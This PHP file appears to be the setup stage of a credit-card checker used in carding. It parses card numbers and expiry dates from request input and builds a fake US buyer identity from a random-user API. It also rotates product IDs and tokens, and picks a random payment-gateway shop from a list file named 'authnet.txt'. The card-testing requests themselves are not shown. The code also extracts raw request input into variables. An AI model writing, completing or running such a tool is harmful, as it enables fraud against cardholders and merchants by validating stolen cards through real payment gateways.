<?php

error_reporting(1);
set_time_limit(0);
date_default_timezone_set('Asia/Jakarta');

# PHP
if ($_SERVER['REQUEST_METHOD'] == "POST") {
    extract($_POST);
} elseif ($_SERVER['REQUEST_METHOD'] == "GET") {
    extract($_GET);
}


# COOKIES
$cookies = tempnam(sys_get_temp_dir(), "cookies");

################################

# CARD
$separa = explode("|", $card);
$cc = $separa[0];
$mm = $separa[1];
$yy = convertYear($separa[2]);
$last4 = substr($cc, -4);
$brand = $cc[0] == "4" ? "visa" : "mc";
$brand2 = $cc[0] == "4" ? "visa" : "mastercard";
$type = $cc[0] == "4" ? "Visa" : "Mastercard";
$card_type = $cc[0] == "4" ? "001" : "002";
$cardType = $cc[0] == "4" ? "visa" : "mastercard";
$cardType2 = $cc[0] == "4" ? "VISA" : ($cc[0] == "5" ? "MASTERCARD" : "JCB");
$otlum = $cc[0] == "4" ? "Visa" : ($cc[0] == "5" ? "MasterCard" : ($cc[0] == "3" ? "American Express" : ($cc[0] == "6" ? "Discover" : 0)));
$otlum2 = $cc[0] == "4" ? "VI" : ($cc[0] == "5" ? "MC" : ($cc[0] == "3" ? "AE" : ($cc[0] == "6" ? "Discover" : 0)));
$bin = substr($cc, 0, 6);
$prefix = substr($cc, 0, 10);

if(strlen($yy) == 4){
    $yy2 = substr($yy, 2);
    };
$mm1 = ltrim($mm, '0');
# FUNCTIONS
function j($string, $start, $end)
{
    $str = explode($start, $string);
    $str = explode($end, $str[1]);
    return $str[0];
}

# YEAR FORMAT
function convertYear($yy) {
    if (strlen($yy) == 4) return $yy;
    $y = intval($yy);
    return ($y >= 50 ? 1900 + $y : 2000 + $y);
}
# session id
function SessionId() {
    // Generate a UUID
    return sprintf('%s-%s-%s-%s-%s',
        bin2hex(random_bytes(4)),
        bin2hex(random_bytes(2)),
        bin2hex(random_bytes(2)),
        bin2hex(random_bytes(2)),
        bin2hex(random_bytes(6))
    );
}

$idid = SessionId();

# id
function generateRandomHex($length = 32) {
    return bin2hex(random_bytes($length / 2));
}
$didi = generateRandomHex();
######### formkey
function generate($len = 20) {
    $word = array_merge(range('a', 'z'), range('A', 'Z'));
    shuffle($word);
    return substr(implode($word), 0, $len);
  }
  
$random = generate();
$formkey = substr(str_shuffle(mt_rand().mt_rand().$random), 0, 16);
###########
function randomStrings($string){
    $characters = implode("", range("a", "z")).implode("", range("A", "Z"));
    $length = strlen($characters);
    $word = "";
    for($string1 = 0; $string1 <= $string; $string1++){
      $word .= $characters[mt_rand(0, $length)];
    }
    return $word;
  }
######## timestamp
$timestamp = round(microtime(true) * 1000);
######## INFO
$ch = curl_init();

curl_setopt($ch, CURLOPT_URL, 'https://randomuser.me/api/?nat=us&results=1');
curl_setopt($ch, CURLOPT_RETURNTRANSFER, 1);
curl_setopt($ch, CURLOPT_CUSTOMREQUEST, 'GET');

$info = curl_exec($ch);
curl_close($ch);

$data = json_decode($info)->results[0];

$first = $data->name->first;
$last = $data->name->last;
$street = $data->location->street->name . ' ' . $data->location->street->number;
$city = $data->location->city;
$state = $data->location->state;
$domain = ["@gmail.com", "@outlook.com", "@yahoo.com"];
$email = substr($first, 0, 6) . substr($last, 0, 6) . rand(100, 999) . $domain[array_rand($domain)];
$pown = $data->phone;
$phone = preg_replace('/\D/', '', $pown);
######## ROTATE PRODUCT IDS
$ids = [60, 278, 396, 433, 3592, 3598, 3599, 3849, 3850, 4005];
$ids = $ids[array_rand($ids)];
######### RANDOM TOKEN
function generateToken(int $length = 32): string {
    // $length must be even for hex; default 32 chars = 16 bytes
    return strtoupper(bin2hex(random_bytes($length / 2)));
}

// example usage:
$token = generateToken();
############ 

$startTime = $timestamp;
##########
function getURL($file='authnet.txt'){
    // Check if file exists
    if (!file_exists($file)) {
        error_log("getURL error: File $file does not exist");
        return null;
    }
    
    $urls = file($file, FILE_IGNORE_NEW_LINES|FILE_SKIP_EMPTY_LINES);
    

    if (empty($urls)) {
        error_log("getURL error: File $file is empty");
        return null;
    }
    
    return $urls[array_rand($urls)];
}


if (!isset($url)) {
    $url = getURL();
}
?>